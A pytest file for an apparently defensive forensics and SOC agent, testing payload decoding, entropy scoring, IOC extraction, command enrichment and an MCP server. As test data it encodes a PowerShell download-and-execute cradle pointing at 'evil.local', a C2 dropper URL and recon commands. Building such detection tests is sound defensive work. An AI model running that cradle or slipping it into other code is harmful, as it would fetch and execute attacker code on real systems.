import base64
import json

from src.agent.nodes import _enrich_encoded_commands, _normalize_jira_json
from src.agent.tools import (
    calculate_entropy,
    decode_base64_payload,
    extract_iocs,
    whois_dns_lookup,
)
from src.mcp_server import handle_mcp_request
from src.schema import ForensicArtifact


def test_decode_powershell_utf16le_base64():
    ps_cmd = "IEX (New-Object Net.WebClient).DownloadString('http://evil.local/a.ps1')"
    b64 = base64.b64encode(ps_cmd.encode("utf-16-le")).decode("ascii")
    decoded = decode_base64_payload.invoke({"encoded_str": b64})
    assert "DownloadString" in decoded
    assert "http://evil.local/a.ps1" in decoded


def test_calculate_entropy_detects_tunnel():
    res = json.loads(calculate_entropy.invoke({"text": "dGhpc2lzYW1hbGljaW91c2V4ZmlsdHJhdGlvbnR1bm5lbHBheWxvYWQ"}))
    assert res["shannon_entropy"] > 4.5
    assert res["anomalous"] is True

    low = json.loads(calculate_entropy.invoke({"text": "www.google.com"}))
    assert low["anomalous"] is False


def test_whois_dns_lookup_local_classification():
    priv = json.loads(whois_dns_lookup.invoke({"indicator": "192.168.1.50"}))
    assert priv["scope"] == "private_rfc1918"

    pub = json.loads(whois_dns_lookup.invoke({"indicator": "10.10.10.50"}))
    assert pub["scope"] == "private_rfc1918"

    ext = json.loads(whois_dns_lookup.invoke({"indicator": "8.8.8.8"}))
    assert ext["scope"] == "public"


def test_extract_iocs_from_text():
    text = "Alert from 203.0.113.10 calling https://evil-c2.org/dropper with hash d41d8cd98f00b204e9800998ecf8427e"
    out = json.loads(extract_iocs.invoke({"text": text}))
    assert "203.0.113.10" in out["ips"]
    assert "https://evil-c2.org/dropper" in out["urls"]
    assert "d41d8cd98f00b204e9800998ecf8427e" in out["hashes"]


def test_enrich_encoded_commands_and_jira_repair():
    b64 = base64.b64encode("whoami /all".encode("utf-16-le")).decode("ascii")
    art = ForensicArtifact(
        timestamp="2026-10-12T10:00:00Z",
        source_type="EVTX_4688",
        host="PC-01",
        user="Admin",
        details=f"Process: powershell.exe -enc {b64}",
    )
    _enrich_encoded_commands([art])
    assert "whoami /all" in art.details

    broken_llm_out = '```json\n{"fields": {"summary": "bad\nnewline"}}\n```'
    repaired = _normalize_jira_json(broken_llm_out, "Timeline X", "Block 1.2.3.4", ["1.2.3.4"])
    parsed = json.loads(repaired)
    assert "fields" in parsed
    assert parsed["fields"]["project"]["key"] == "SOC"


def test_mcp_server_protocol():
    init_resp = handle_mcp_request({"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {}})
    assert init_resp["result"]["serverInfo"]["name"] == "sentinel-dfir-mcp"

    list_resp = handle_mcp_request({"jsonrpc": "2.0", "id": 2, "method": "tools/list", "params": {}})
    tool_names = [t["name"] for t in list_resp["result"]["tools"]]
    assert "parse_forensic_file" in tool_names
    assert "decode_obfuscated_payload" in tool_names

    b64 = base64.b64encode(b"net user /domain").decode("ascii")
    call_resp = handle_mcp_request({
        "jsonrpc": "2.0",
        "id": 3,
        "method": "tools/call",
        "params": {"name": "decode_obfuscated_payload", "arguments": {"encoded_str": b64}},
    })
    assert not call_resp["result"]["isError"]
    assert "net user /domain" in call_resp["result"]["content"][0]["text"]

    parse_resp = handle_mcp_request({
        "jsonrpc": "2.0",
        "id": 4,
        "method": "tools/call",
        "params": {"name": "parse_forensic_file", "arguments": {"file_path": "demo_data/phishing_attack.eml"}},
    })
    assert not parse_resp["result"]["isError"]
    parsed_artifacts = json.loads(parse_resp["result"]["content"][0]["text"])
    assert len(parsed_artifacts) >= 2
